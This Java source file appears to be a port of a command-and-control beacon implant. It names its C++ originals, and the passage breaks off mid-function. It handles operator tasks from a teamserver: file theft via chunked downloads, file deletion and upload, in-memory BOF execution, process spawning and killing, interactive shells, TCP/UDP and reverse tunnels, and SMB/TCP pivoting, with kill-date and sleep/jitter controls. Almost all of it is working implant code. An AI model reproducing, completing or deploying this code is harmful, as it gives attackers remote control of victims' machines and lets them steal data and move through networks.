import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.IOException;
import java.net.DatagramPacket;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.net.ServerSocket;
import java.net.Socket;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Random;

/**
 * Commands - the task handlers of src_beacon/beacon/Commander.cpp plus the
 * pending-work pumps of Downloader.cpp / JobsController.cpp / Proxyfire.cpp / Pivotter.cpp.
 *
 * Downlink stream (teamserver -> agent, LITTLE-endian):
 *   [4B totalSize][commandId][args...][taskId] ...
 * Uplink records are appended to the shared BIG-endian out packer.
 */
final class Commands {

	/// task / command ids (defines.h + Commander.h + Proxyfire.h + JobsController.h + Downloader.h)

	static final int COMMAND_SAVE_MEMORY   = 0x2321;
	static final int COMMAND_CAT           = 24;
	static final int COMMAND_CD            = 8;
	static final int COMMAND_COPY          = 12;
	static final int COMMAND_DISKS         = 15;
	static final int COMMAND_DOWNLOAD      = 32;
	static final int COMMAND_DOWNLOAD_STATE = 35;
	static final int COMMAND_EXEC_BOF      = 50;
	static final int COMMAND_EXEC_BOF_OUT  = 51;
	static final int COMMAND_GETUID        = 22;
	static final int COMMAND_JOBS_LIST     = 46;
	static final int COMMAND_JOBS_KILL     = 47;
	static final int COMMAND_LINK          = 38;
	static final int COMMAND_LS            = 14;
	static final int COMMAND_MV            = 18;
	static final int COMMAND_MKDIR         = 27;
	static final int COMMAND_PIVOT_EXEC    = 37;
	static final int COMMAND_PROFILE       = 21;
	static final int COMMAND_PS_LIST       = 41;
	static final int COMMAND_PS_KILL       = 42;
	static final int COMMAND_PS_RUN        = 43;
	static final int COMMAND_PWD           = 4;
	static final int COMMAND_REV2SELF      = 23;
	static final int COMMAND_RM            = 17;
	static final int COMMAND_SHELL_START   = 71;
	static final int COMMAND_SHELL_WRITE   = 72;
	static final int COMMAND_TERMINATE     = 10;
	static final int COMMAND_TUNNEL_START_TCP   = 62;
	static final int COMMAND_TUNNEL_START_UDP   = 63;
	static final int COMMAND_TUNNEL_WRITE_TCP   = 64;
	static final int COMMAND_TUNNEL_WRITE_UDP   = 65;
	static final int COMMAND_TUNNEL_CLOSE       = 66;
	static final int COMMAND_TUNNEL_REVERSE     = 67;
	static final int COMMAND_TUNNEL_ACCEPT      = 68;
	static final int COMMAND_TUNNEL_PAUSE       = 69;
	static final int COMMAND_TUNNEL_RESUME      = 70;
	static final int COMMAND_UNLINK        = 39;
	static final int COMMAND_UPLOAD        = 33;
	static final int COMMAND_JOB           = 0x8437;
	static final int COMMAND_ERROR         = 0x1111ffff;

	/// states

	static final int JOB_TYPE_PROCESS  = 3;
	static final int JOB_TYPE_SHELL    = 4;
	static final int JOB_TYPE_ASYNCBOF = 5;
	static final int JOB_STATE_STARTING = 0;
	static final int JOB_STATE_RUNNING  = 1;
	static final int JOB_STATE_FINISHED = 2;
	static final int JOB_STATE_KILLED   = 3;

	private static final int DOWNLOAD_START    = 1;
	private static final int DOWNLOAD_CONTINUE = 2;
	private static final int DOWNLOAD_FINISH   = 3;
	private static final int DOWNLOAD_STATE_RUNNING  = 1;
	private static final int DOWNLOAD_STATE_FINISHED = 3;
	private static final int DOWNLOAD_STATE_CANCELED = 4;

	private static final int TUNNEL_MODE_SEND_TCP = 0;
	private static final int TUNNEL_MODE_SEND_UDP = 1;
	private static final int TUNNEL_MODE_REVERSE_TCP = 2;
	private static final int TUNNEL_STATE_CLOSE   = 0;
	private static final int TUNNEL_STATE_READY   = 1;
	private static final int TUNNEL_CREATE_SUCCESS = 0;
	private static final int TUNNEL_CREATE_ERROR   = 1;

	private static final int PIVOT_TYPE_SMB        = 1;
	private static final int PIVOT_TYPE_TCP        = 2;
	private static final int PIVOT_TYPE_DISCONNECT = 10;

	/// win32 error codes used by the error records
	private static final int ERROR_FILE_NOT_FOUND  = 2;
	private static final int ERROR_PATH_NOT_FOUND  = 3;
	private static final int ERROR_NOT_SUPPORTED   = 50;

	/// state

	private final Packer out;
	private final Profile profile;
	private final Random rnd = new Random();

	private String workingDir = new File(".").getAbsolutePath();
	private int chunkSize;

	int sleepDelay;
	int jitterDelay;
	int killDate;
	int workingTime;
	int exitMethod;
	int exitTaskId;
	boolean active = true;

	private final List<Download> downloads = new ArrayList<>();
	private final List<Job> jobs = new ArrayList<>();
	private final Map<Long, Memory> memorys = new HashMap<>();
	private final List<Tunnel> tunnels = new ArrayList<>();
	private final List<Pivot> pivots = new ArrayList<>();

	Commands(Packer out, Profile profile) {
		this.out = out;
		this.profile = profile;
		this.sleepDelay = profile.sleepDelay > 0 ? profile.sleepDelay : 1;
		this.jitterDelay = profile.jitterDelay;
		this.killDate = profile.killDate;
		this.workingTime = profile.workingTime;
		this.chunkSize = profile.protocol() == Transport.DNS ? 0x8000 : 0x19000;
	}

	/// PROCESSING (Commander::ProcessCommandTasks)

	void processTasks(byte[] recv) {
		if (recv == null || recv.length < 8) return;

		Packer in = new Packer(recv);
		long packerSize = in.read32();
		if (packerSize > recv.length - 4) return;

		int stop = recv.length - (int) packerSize;
		while (in.position() < (int) packerSize + 4 && in.remaining() > 0) {
			int commandId = (int) in.read32();
			switch (commandId) {
				case COMMAND_CAT:      cmdCat(in);      break;
				case COMMAND_CD:       cmdCd(in);       break;
				case COMMAND_COPY:     cmdCp(in);       break;
				case COMMAND_DISKS:    cmdDisks(in);    break;
				case COMMAND_DOWNLOAD: cmdDownload(in); break;
				case COMMAND_DOWNLOAD_STATE: cmdDownloadState(in); break;
				case COMMAND_EXEC_BOF: cmdExecBof(in);  break;
				case COMMAND_GETUID:   cmdGetUid(in);   break;
				case COMMAND_JOBS_LIST: cmdJobsList(in); break;
				case COMMAND_JOBS_KILL: cmdJobsKill(in); break;
				case COMMAND_LINK:     cmdLink(in);     break;
				case COMMAND_LS:       cmdLs(in);       break;
				case COMMAND_MV:       cmdMv(in);       break;
				case COMMAND_MKDIR:    cmdMkdir(in);    break;
				case COMMAND_PIVOT_EXEC: cmdPivotExec(in); break;
				case COMMAND_PROFILE:  cmdProfile(in);  break;
				case COMMAND_PS_LIST:  cmdPsList(in);   break;
				case COMMAND_PS_KILL:  cmdPsKill(in);   break;
				case COMMAND_PS_RUN:   cmdPsRun(in);    break;
				case COMMAND_PWD:      cmdPwd(in);      break;
				case COMMAND_REV2SELF: cmdRev2Self(in); break;
				case COMMAND_RM:       cmdRm(in);       break;
				case COMMAND_SHELL_START: cmdShellStart(in); break;
				case COMMAND_SHELL_WRITE: cmdShellWrite(in); break;
				case COMMAND_TERMINATE: cmdTerminate(in); break;
				case COMMAND_TUNNEL_START_TCP:  cmdTunnelTcp(in);  break;
				case COMMAND_TUNNEL_START_UDP:  cmdTunnelUdp(in);  break;
				case COMMAND_TUNNEL_WRITE_TCP:  cmdTunnelWrite(in); break;
				case COMMAND_TUNNEL_WRITE_UDP:  cmdTunnelWriteUdp(in); break;
				case COMMAND_TUNNEL_PAUSE:      in.read32(); break;
				case COMMAND_TUNNEL_RESUME:     in.read32(); break;
				case COMMAND_TUNNEL_CLOSE:      cmdTunnelClose(in); break;
				case COMMAND_TUNNEL_REVERSE:    cmdTunnelReverse(in); break;
				case COMMAND_UNLINK:   cmdUnlink(in);   break;
				case COMMAND_UPLOAD:   cmdUpload(in);   break;
				case COMMAND_SAVE_MEMORY: cmdSaveMemory(in); break;
				default: break;
			}
			if (in.remaining() <= stop) break;
		}
	}

	/// PENDING WORK (MainAgent loop, after ProcessCommandTasks)

	void processPending() {
		processDownloader();
		processJobs();
		processTunnels();
		processPivots();
	}

	/// COMMANDS

	private void cmdCat(Packer in) {
		String path = in.readString();
		long taskId = in.read32();
		out.put32(taskId);

		try {
			byte[] content = new byte[2048];
			int read;
			try (java.io.FileInputStream fis = new java.io.FileInputStream(path)) {
				read = fis.read(content);
			}
			if (read < 0) read = 0;
			byte[] data = new byte[read];
			System.arraycopy(content, 0, data, 0, read);
			out.put32(COMMAND_CAT);
			out.putBytes(path.getBytes(StandardCharsets.UTF_8));
			out.putBytes(data);
		}
		catch (Exception e) {
			error(ERROR_FILE_NOT_FOUND);
		}
	}

	private void cmdCd(Packer in) {
		String path = in.readString();
		long taskId = in.read32();
		out.put32(taskId);

		File dir = new File(path);
		if (!dir.exists()) {
			error(ERROR_PATH_NOT_FOUND);
			return;
		}
		this.workingDir = absolute(path);
		out.put32(COMMAND_CD);
		out.putBytes(this.workingDir.getBytes(StandardCharsets.UTF_8));
	}

	private void cmdCp(Packer in) {
		String src = in.readString();
		String dst = in.readString();
		long taskId = in.read32();
		out.put32(taskId);

		if (copy(new File(src), new File(dst))) out.put32(COMMAND_COPY);
		else error(ERROR_FILE_NOT_FOUND);
	}

	private void cmdDisks(Packer in) {
		long taskId = in.read32();
		out.put32(taskId);
		out.put32(COMMAND_DISKS);

		File[] roots = File.listRoots();
		if (roots == null || roots.length == 0) {
			out.put8(0);
			out.put32(ERROR_FILE_NOT_FOUND);
			return;
		}

		out.put8(1);
		int index = out.size();
		out.put32(0);

		int count = 0;
		for (File root : roots) {
			String name = root.getPath();
			if (name.isEmpty()) continue;
			out.put8(name.charAt(0));
			out.put32(driveType(name));
			count++;
		}
		out.set32(index, count);
	}

	private void cmdDownload(Packer in) {
		String path = in.readString();
		long taskId = in.read32();
		out.put32(taskId);

		File file = new File(path);
		if (!file.exists()) {
			error(ERROR_FILE_NOT_FOUND);
			return;
		}

		Download data = new Download();
		data.taskId = taskId;
		data.fileId = nextId();
		data.fileSize = file.length();
		data.fullPath = absolute(path);
		data.index = 0;
		data.state = DOWNLOAD_STATE_RUNNING;
		this.downloads.add(data);

		out.put32(COMMAND_DOWNLOAD);
		out.put32(data.fileId);
		out.put8(DOWNLOAD_START);
		out.put64(data.fileSize);
		out.putBytes(data.fullPath.getBytes(StandardCharsets.UTF_8));
	}

	private void cmdDownloadState(Packer in) {
		int newState = (int) in.read32();
		long fileId = in.read32();
		long taskId = in.read32();

		boolean found = false;
		for (Download data : this.downloads) {
			if (data.fileId == fileId) {
				data.state = newState;
				found = true;
				break;
			}
		}

		out.put32(taskId);
		if (found) {
			out.put32(COMMAND_DOWNLOAD_STATE);
			out.put32(fileId);
			out.put8(newState);
		}
		else {
			error(ERROR_FILE_NOT_FOUND);
		}
	}

	private void cmdExecBof(Packer in) {
		int async = in.read8();
		byte[] entry = in.readBytes();
		byte[] bof = in.readBytes();
		byte[] args = in.readBytes();
		long taskId = in.read32();

		String name = entryName(entry);

		if (async != 0) {
			Job job = new Job();
			job.jobId = taskId;
			job.jobType = JOB_TYPE_ASYNCBOF;
			job.jobState = JOB_STATE_RUNNING;
			job.records = new Packer();
			this.jobs.add(job);

			final byte[] fBof = bof;
			final byte[] fArgs = args;
			final String fName = name;
			Runnable work = new Runnable() {
				public void run() {
					Packer records = Pic.execute(fBof, fName, fArgs, job.jobId);
					if (records != null) job.records.putFlat(records.toByteArray());
					job.done = true;
				}
			};
			new Thread(work, "ax-bof").start();
			// COMMAND_EXEC_BOF state=1: the task stays open until the job flushes its records
			out.put32(taskId);
			out.put32(COMMAND_EXEC_BOF);
			out.put8(1);
			return;
		}

		Packer records = Pic.execute(bof, name, args, taskId);
		if (records == null) {
			if (Pic._initError != null) Pic._initError.printStackTrace(System.out);
			errorNew(taskId, ERROR_NOT_SUPPORTED);
			return;
		}
		if (records.size() > 0) out.putFlat(records.toByteArray());

		out.put32(taskId);
		out.put32(COMMAND_EXEC_BOF);
		out.put8(0);
	}

	private static String entryName(byte[] entry) {
		String name = entry == null ? "" : new String(entry, StandardCharsets.UTF_8);
		int nul = name.indexOf('\0');
		if (nul >= 0) name = name.substring(0, nul);
		return name.isEmpty() ? "go" : name;
	}

	private void cmdGetUid(Packer in) {
		long taskId = in.read32();
		out.put32(taskId);
		out.put32(COMMAND_GETUID);
		out.put8(Agent.isElevated() ? 1 : 0);
		out.putString(Agent.domain());
		out.putString(Agent.userName());
	}

	private void cmdJobsList(Packer in) {
		long taskId = in.read32();
		out.put32(taskId);
		out.put32(COMMAND_JOBS_LIST);
		out.put32(this.jobs.size());

		for (Job job : this.jobs) {
			out.put32(job.jobId);
			out.put16(job.jobType);
			out.put16(job.pid);
		}
	}

	private void cmdJobsKill(Packer in) {
		long jobId = in.read32();
		long taskId = in.read32();
		out.put32(taskId);
		out.put32(COMMAND_JOBS_KILL);

		boolean found = false;
		for (Job job : this.jobs) {
			if (job.jobId == jobId) {
				job.jobState = JOB_STATE_KILLED;
				found = true;
				break;
			}
		}

		out.put8(found ? 1 : 0);
		out.put32(jobId);
	}

	private void cmdLink(Packer in) {
		long pivotType = in.read32();

		if (pivotType == PIVOT_TYPE_SMB) {
			String pipe = in.readString();
			long taskId = in.read32();
			linkSmb(taskId, pipe);
		}
		else if (pivotType == PIVOT_TYPE_TCP) {
			String address = in.readString();
			int port = (int) in.read32();
			long taskId = in.read32();
			linkTcp(taskId, address, port);
		}
	}

	private void cmdLs(Packer in) {
		String path = in.readString();
		long taskId = in.read32();
		out.put32(taskId);
		out.put32(COMMAND_LS);

		String full = path;
		boolean isFile = true;
		try {
			if (path.length() == 2 && path.charAt(1) == ':') {
				// drive letter only
			}
			else {
				full = absolute(path);
			}

			File target = new File(full);
			if (!target.exists()) {
				out.put8(0);
				out.put32(ERROR_FILE_NOT_FOUND);
				return;
			}

			isFile = target.isFile();
			String pattern = full;
			List<File> list = new ArrayList<>();
			if (isFile) {
				list.add(target);
			}
			else {
				pattern = full.endsWith("\\") || full.endsWith("/") ? full : full + "\\";
				File[] files = target.listFiles();
				if (files != null) {
					for (File f : files) list.add(f);
				}
			}

			out.put8(1);
			out.putString(isFile ? pattern : pattern + "*");

			int index = out.size();
			out.put32(0);
			int count = 0;
			for (File f : list) {
				String name = f.getName();
				if (name.isEmpty()) name = pattern;
				out.put8(f.isDirectory() ? 1 : 0);
				out.put64(f.length());
				out.put32(f.lastModified() / 1000L);
				out.putString(name);
				count++;
			}
			out.set32(index, count);
		}
		catch (Exception e) {
			out.put8(0);
			out.put32(ERROR_FILE_NOT_FOUND);
		}
	}

	private void cmdMkdir(Packer in) {
		String path = in.readString();
		long taskId = in.read32();
		out.put32(taskId);

		if (new File(path).mkdirs()) {
			out.put32(COMMAND_MKDIR);
			out.putBytes(path.getBytes(StandardCharsets.UTF_8));
		}
		else {
			error(ERROR_FILE_NOT_FOUND);
		}
	}

	private void cmdMv(Packer in) {
		String src = in.readString();
		String dst = in.readString();
		long taskId = in.read32();
		out.put32(taskId);

		if (move(new File(src), new File(dst))) out.put32(COMMAND_MV);
		else error(ERROR_FILE_NOT_FOUND);
	}

	private void cmdPivotExec(Packer in) {
		long pivotId = in.read32();
		byte[] data = in.readBytes();
		in.read32();

		for (Pivot pivot : this.pivots) {
			if (pivot.id == pivotId) {
				pivot.write(data);
				break;
			}
		}
	}

	private void cmdProfile(Packer in) {
		long subcommand = in.read32();

		if (subcommand == 1) {
			this.sleepDelay = (int) in.read32();
			this.jitterDelay = (int) in.read32();
			long taskId = in.read32();

			out.put32(taskId);
			out.put32(COMMAND_PROFILE);
			out.put32(subcommand);
			out.put32(this.sleepDelay);
			out.put32(this.jitterDelay);
		}
		else if (subcommand == 2) {
			this.chunkSize = (int) in.read32();
			long taskId = in.read32();

			out.put32(taskId);
			out.put32(COMMAND_PROFILE);
			out.put32(subcommand);
			out.put32(this.chunkSize);
		}
		else if (subcommand == 3) {
			this.killDate = (int) in.read32();
			long taskId = in.read32();

			out.put32(taskId);
			out.put32(COMMAND_PROFILE);
			out.put32(subcommand);
			out.put32(this.killDate);
		}
		else if (subcommand == 4) {
			this.workingTime = (int) in.read32();
			long taskId = in.read32();

			out.put32(taskId);
			out.put32(COMMAND_PROFILE);
			out.put32(subcommand);
			out.put32(this.workingTime);
		}
		else if (subcommand == 5) {
			this.profile.burstEnabled = (int) in.read32();
			this.profile.burstSleep = (int) in.read32();
			this.profile.burstJitter = (int) in.read32();
			long taskId = in.read32();

			out.put32(taskId);
			out.put32(COMMAND_PROFILE);
			out.put32(subcommand);
			out.put32(this.profile.burstEnabled);
			out.put32(this.profile.burstSleep);
			out.put32(this.profile.burstJitter);
		}
		else if (subcommand == 6) {
			long taskId = in.read32();

			out.put32(taskId);
			out.put32(COMMAND_PROFILE);
			out.put32(subcommand);
			out.put32(this.profile.burstEnabled);
			out.put32(this.profile.burstSleep);
			out.put32(this.profile.burstJitter);
		}
	}

	private void cmdPsList(Packer in) {
		long taskId = in.read32();
		out.put32(taskId);
		out.put32(COMMAND_PS_LIST);
		out.put8(1);

		int index = out.size();
		out.put32(0);

		int count = Agent.listProcesses(out);
		out.set32(index, count < 0 ? 87 : count);
	}

	private void cmdPsKill(Packer in) {
		long pid = in.read32();
		long taskId = in.read32();
		out.put32(taskId);

		if (Agent.killProcess(pid)) {
			out.put32(COMMAND_PS_KILL);
			out.put32(pid);
		}
		else {
			error(ERROR_FILE_NOT_FOUND);
		}
	}

	private void cmdPsRun(Packer in) {
		int progOutput = in.read8();
		in.read8();                                  // useToken (native token handling)
		in.read32();                                 // process creation flags
		byte[] progArgs = in.readBytes();
		long taskId = in.read32();

		Job job = new Job();
		job.jobId = taskId;
		job.jobType = JOB_TYPE_PROCESS;
		job.jobState = JOB_STATE_RUNNING;
		job.captures = progOutput != 0;

		int pid = Agent.runProcess(progArgs, job);
		out.put32(taskId);

		if (pid > 0) {
			job.pid = pid;
			this.jobs.add(job);

			out.put32(COMMAND_PS_RUN);
			out.put32(pid);
			out.put8(progOutput);
			out.putBytes(progArgs == null ? new byte[0] : progArgs);
		}
		else {
			error(ERROR_FILE_NOT_FOUND);
		}
	}

	private void cmdPwd(Packer in) {
		long taskId = in.read32();
		out.put32(taskId);
		out.put32(COMMAND_PWD);
		out.putBytes(this.workingDir.getBytes(StandardCharsets.UTF_8));
	}

	private void cmdRev2Self(Packer in) {
		long taskId = in.read32();
		out.put32(taskId);
		out.put32(COMMAND_REV2SELF);
		Agent.revToSelf();
	}

	private void cmdRm(Packer in) {
		String path = in.readString();
		long taskId = in.read32();
		out.put32(taskId);

		File target = new File(path);
		if (!target.exists()) {
			error(ERROR_FILE_NOT_FOUND);
			return;
		}

		boolean directory = target.isDirectory();
		boolean removed = directory
				? deleteTree(target)
				: (target.delete() || !target.exists());

		if (removed) {
			out.put32(COMMAND_RM);
			out.put8(directory ? 1 : 0);
		}
		else {
			error(ERROR_FILE_NOT_FOUND);
		}
	}

	private void cmdShellStart(Packer in) {
		long shellId = in.read32();
		byte[] progArgs = in.readBytes();
		in.read32();

		Job job = new Job();
		job.jobId = shellId;
		job.jobType = JOB_TYPE_SHELL;
		job.jobState = JOB_STATE_RUNNING;
		job.captures = true;

		int pid = Agent.startShell(progArgs, job);
		if (pid > 0) {
			job.pid = pid;
			this.jobs.add(job);

			out.put32(shellId);
			out.put32(COMMAND_JOB);
			out.put8(JOB_TYPE_SHELL);
			out.put8(JOB_STATE_STARTING);
		}
		else {
			out.put32(shellId);
			out.put32(COMMAND_JOB);
			out.put8(JOB_TYPE_SHELL);
			out.put8(JOB_STATE_FINISHED);
			out.put32(ERROR_FILE_NOT_FOUND);
		}
	}

	private void cmdShellWrite(Packer in) {
		long jobId = in.read32();
		byte[] data = in.readBytes();
		in.read32();

		for (Job job : this.jobs) {
			if (job.jobId == jobId) {
				Agent.writeShell(job, data);
				break;
			}
		}
	}

	private void cmdTerminate(Packer in) {
		this.exitMethod = (int) in.read32();
		this.exitTaskId = (int) in.read32();
		this.active = false;
	}

	/// tunnels

	private void cmdTunnelTcp(Packer in) {
		long channelId = in.read32();
		int type = (int) in.read32();
		String address = in.readString();
		int port = (int) in.read32();
		in.read32();

		try {
			Tunnel tunnel = new Tunnel();
			tunnel.id = channelId;
			tunnel.type = type;
			tunnel.mode = TUNNEL_MODE_SEND_TCP;
			tunnel.state = TUNNEL_STATE_READY;
			tunnel.sock = new Socket(address, port);
			this.tunnels.add(tunnel);
			packStatus(channelId, COMMAND_TUNNEL_START_TCP, type, TUNNEL_CREATE_SUCCESS);
		}
		catch (Exception e) {
			packStatus(channelId, COMMAND_TUNNEL_START_TCP, type, TUNNEL_CREATE_ERROR);
		}
	}

	private void cmdTunnelUdp(Packer in) {
		long channelId = in.read32();
		String address = in.readString();
		int port = (int) in.read32();
		in.read32();

		try {
			Tunnel tunnel = new Tunnel();
			tunnel.id = channelId;
			tunnel.type = 2;
			tunnel.mode = TUNNEL_MODE_SEND_UDP;
			tunnel.state = TUNNEL_STATE_READY;
			tunnel.udp = new DatagramSocket();
			tunnel.address = InetAddress.getByName(address);
			tunnel.port = port;
			this.tunnels.add(tunnel);
			packStatus(channelId, COMMAND_TUNNEL_START_TCP, 2, TUNNEL_CREATE_SUCCESS);
		}
		catch (Exception e) {
			packStatus(channelId, COMMAND_TUNNEL_START_TCP, 2, TUNNEL_CREATE_ERROR);
		}
	}

	private void cmdTunnelWrite(Packer in) {
		long channelId = in.read32();
		byte[] data = in.readBytes();
		in.read32();

		for (Tunnel tunnel : this.tunnels) {
			if (tunnel.id != channelId || tunnel.state != TUNNEL_STATE_READY) continue;
			if (tunnel.sock != null && data != null) {
				try {
					tunnel.sock.getOutputStream().write(data);
					tunnel.sock.getOutputStream().flush();
				}
				catch (IOException e) {
					tunnel.state = TUNNEL_STATE_CLOSE;
					packStatus(channelId, COMMAND_TUNNEL_CLOSE, 0, TUNNEL_CREATE_ERROR);
				}
			}
			return;
		}
	}

	private void cmdTunnelWriteUdp(Packer in) {
		long channelId = in.read32();
		byte[] data = in.readBytes();
		in.read32();

		for (Tunnel tunnel : this.tunnels) {
			if (tunnel.id != channelId || tunnel.state != TUNNEL_STATE_READY) continue;
			if (tunnel.udp != null && data != null) {
				try {
					tunnel.udp.send(new DatagramPacket(data, data.length, tunnel.address, tunnel.port));
				}
				catch (IOException e) {
					tunnel.state = TUNNEL_STATE_CLOSE;
				}
			}
			return;
		}
	}

	private void cmdTunnelClose(Packer in) {
		long channelId = in.read32();
		for (Tunnel tunnel : this.tunnels) {
			if (tunnel.id == channelId) {
				tunnel.close();
				break;
			}
		}
	}

	private void cmdTunnelReverse(Packer in) {
		long tunnelId = in.read32();
		int port = (int) in.read32();
		in.read32();

		try {
			Tunnel tunnel = new Tunnel();
			tunnel.id = tunnelId;
			tunnel.type = 5;
			tunnel.mode = TUNNEL_MODE_REVERSE_TCP;
			tunnel.state = TUNNEL_STATE_READY;
			tunnel.listener = new ServerSocket(port);
			this.tunnels.add(tunnel);
			packStatus(tunnelId, COMMAND_TUNNEL_REVERSE, 5, TUNNEL_STATE_READY);
		}
		catch (Exception e) {
			packStatus(tunnelId, COMMAND_TUNNEL_REVERSE, 5, TUNNEL_CREATE_ERROR);
		}
	}

	private void packStatus(long channelId, int commandId, int type, int result) {
		out.put32(channelId);
		out.put32(commandId);
		out.put32(type);
		out.put32(result);
	}

	/// pivots

	private void linkSmb(long taskId, String pipe) {
		try {
			Object handle = Transport.pipeOpen(pipe);
			if (handle == null) {
				errorNew(taskId, ERROR_FILE_NOT_FOUND);
				return;
			}
			byte[] frame = Transport.pipeReadFrame(handle);
			if (frame == null) {
				Transport.pipeClose(handle);
				errorNew(taskId, ERROR_FILE_NOT_FOUND);
				return;
			}

			Pivot pivot = new Pivot();
			pivot.id = taskId;
			pivot.type = PIVOT_TYPE_SMB;
			pivot.pipe = handle;
			this.pivots.add(pivot);

			packLink(taskId, PIVOT_TYPE_SMB, frame);
		}
		catch (Throwable e) {
			errorNew(taskId, ERROR_FILE_NOT_FOUND);
		}
	}

	private void linkTcp(long taskId, String address, int port) {
		try {
			Socket sock = new Socket(address, port);
			byte[] frame = readTcpFrame(sock, null);
			if (frame == null) {
				sock.close();
				errorNew(taskId, ERROR_FILE_NOT_FOUND);
				return;
			}

			Pivot pivot = new Pivot();
			pivot.id = taskId;
			pivot.type = PIVOT_TYPE_TCP;
			pivot.sock = sock;
			this.pivots.add(pivot);

			packLink(taskId, PIVOT_TYPE_TCP, frame);
		}
		catch (Exception e) {
			errorNew(taskId, ERROR_FILE_NOT_FOUND);
		}
	}

	/** [taskId][COMMAND_LINK][type(1)][listenerType int][frame bytes 4..] */
	private void packLink(long taskId, int type, byte[] frame) {
		out.put32(taskId);
		out.put32(COMMAND_LINK);
		out.put8(type);
		out.put32(Transport.le32Of(frame, 0));
		out.putBytes(Transport.slice(frame, 4, frame.length - 4));
	}

	private void cmdUnlink(Packer in) {
		long pivotId = in.read32();
		long taskId = in.read32();

		int result = 0;
		for (int i = 0; i < this.pivots.size(); i++) {
			Pivot pivot = this.pivots.get(i);
			if (pivot.id == pivotId) {
				result = pivot.type;
				pivot.close();
				this.pivots.remove(i);
				break;
			}
		}

		out.put32(taskId);
		out.put32(COMMAND_UNLINK);
		out.put32(pivotId);
		out.put8(result);
	}

	/// upload / memory

	private void cmdUpload(Packer in) {
		long memoryId = in.read32();
		String path = in.readString();
		long taskId = in.read32();
		out.put32(taskId);

		Memory memory = this.memorys.get(memoryId);
		if (memory == null) return;

		this.memorys.remove(memoryId);
		if (!memory.complete) {
			error(ERROR_FILE_NOT_FOUND);
			return;
		}

		try {
			File target = new File(path);
			if (target.exists() || writeAll(target, memory.bytes())) {
				out.put32(COMMAND_UPLOAD);
			}
			else {
				error(ERROR_FILE_NOT_FOUND);
			}
		}
		catch (Exception e) {
			error(ERROR_FILE_NOT_FOUND);
		}
	}

	private void cmdSaveMemory(Packer in) {
		long memoryId = in.read32();
		int totalSize = (int) in.read32();
		byte[] chunk = in.readBytes();
		in.read32();

		Memory memory = this.memorys.get(memoryId);
		if (memory == null) {
			memory = new Memory(totalSize);
			this.memorys.put(memoryId, memory);
		}
		memory.append(chunk);
	}

	/// pending pumps

	private void processDownloader() {
		for (int i = 0; i < this.downloads.size(); i++) {
			Download data = this.downloads.get(i);

			if (data.state == DOWNLOAD_STATE_RUNNING) {
				byte[] buffer = new byte[this.chunkSize];
				int read = 0;
				try (java.io.FileInputStream fis = new java.io.FileInputStream(data.fullPath)) {
					fis.skip(data.index);
					read = fis.read(buffer);
				}
				catch (Exception e) {
					read = -1;
				}

				if (read > 0) {
					data.index += read;
					out.put32(data.taskId);
					out.put32(COMMAND_DOWNLOAD);
					out.put32(data.fileId);
					out.put8(DOWNLOAD_CONTINUE);
					out.putBytes(Transport.slice(buffer, 0, read));

					if (data.index == data.fileSize) data.state = DOWNLOAD_STATE_FINISHED;
				}
				else {
					data.state = DOWNLOAD_STATE_CANCELED;
					out.put32(data.taskId);
					out.put32(COMMAND_DOWNLOAD_STATE);
					out.put32(data.fileId);
					out.put8(data.state);
				}
			}

			if (data.state == DOWNLOAD_STATE_FINISHED) {
				out.put32(data.taskId);
				out.put32(COMMAND_DOWNLOAD);
				out.put32(data.fileId);
				out.put8(DOWNLOAD_FINISH);
				this.downloads.remove(i);
				i--;
			}
			else if (data.state == DOWNLOAD_STATE_CANCELED) {
				this.downloads.remove(i);
				i--;
			}
		}
	}

	private void processJobs() {
		for (int i = 0; i < this.jobs.size(); i++) {
			Job job = this.jobs.get(i);

			// Boffer::ProcessAsyncBofs - flat 51 records, no job record
			if (job.jobType == JOB_TYPE_ASYNCBOF) {
				if (job.records != null && job.records.size() > 0) {
					out.putFlat(job.records.toByteArray());
					job.records.clear();
				}
				if (job.done) {
					// close the task like the sync path, so it leaves RunningTasks
					out.put32(job.jobId);
					out.put32(COMMAND_EXEC_BOF);
					out.put8(0);
					this.jobs.remove(i);
					i--;
				}
				continue;
			}

			// JobsController::ProcessJobs
			drainOutput(job);

			if (job.jobState == JOB_STATE_RUNNING && Agent.jobFinished(job)) {
				job.jobState = job.jobType == JOB_TYPE_SHELL ? JOB_STATE_KILLED : JOB_STATE_FINISHED;
			}

			if (job.jobState == JOB_STATE_KILLED || job.jobState == JOB_STATE_FINISHED) {
				drainOutput(job);
				Agent.closeJob(job);

				out.put32(job.jobId);
				out.put32(COMMAND_JOB);
				out.put8(job.jobType);
				out.put8(job.jobState);
				if (job.jobType == JOB_TYPE_SHELL && job.jobState == JOB_STATE_FINISHED) {
					out.put32(job.lastError);
				}

				this.jobs.remove(i);
				i--;
			}
		}
	}

	/** one [jobId][0x8437][type][RUNNING][array] record per accumulated chunk */
	private void drainOutput(Job job) {
		if (job.bytes == null || job.bytes.size() == 0) return;

		out.put32(job.jobId);
		out.put32(COMMAND_JOB);
		out.put8(job.jobType);
		out.put8(JOB_STATE_RUNNING);
		out.putBytes(job.bytes.toByteArray());
		job.bytes.reset();
	}

	private void processTunnels() {
		for (int i = 0; i < this.tunnels.size(); i++) {
			Tunnel tunnel = this.tunnels.get(i);

			if (tunnel.state == TUNNEL_STATE_CLOSE) {
				tunnel.close();
				this.tunnels.remove(i);
				i--;
				continue;
			}

			if (tunnel.mode == TUNNEL_MODE_REVERSE_TCP && tunnel.listener != null) {
				try {
					if (tunnel.listener != null) {
						Socket accepted = tunnel.listener.accept();
						long channelId = nextId();

						Tunnel child = new Tunnel();
						child.id = channelId;
						child.type = 5;
						child.mode = TUNNEL_MODE_SEND_TCP;
						child.state = TUNNEL_STATE_READY;
						child.sock = accepted;
						this.tunnels.add(child);

						out.put32(tunnel.id);
						out.put32(COMMAND_TUNNEL_ACCEPT);
						out.put32(channelId);
					}
				}
				catch (IOException ignored) {
				}
				continue;
			}

			if (tunnel.mode == TUNNEL_MODE_SEND_TCP && tunnel.sock != null) {
				readTcpTunnel(tunnel);
			}
			else if (tunnel.mode == TUNNEL_MODE_SEND_UDP && tunnel.udp != null) {
				readUdpTunnel(tunnel);
			}
		}
	}

	private void readTcpTunnel(Tunnel tunnel) {
		try {
			int guard = 16;
			while (guard-- > 0 && tunnel.sock != null && tunnel.sock.getInputStream().available() > 0) {
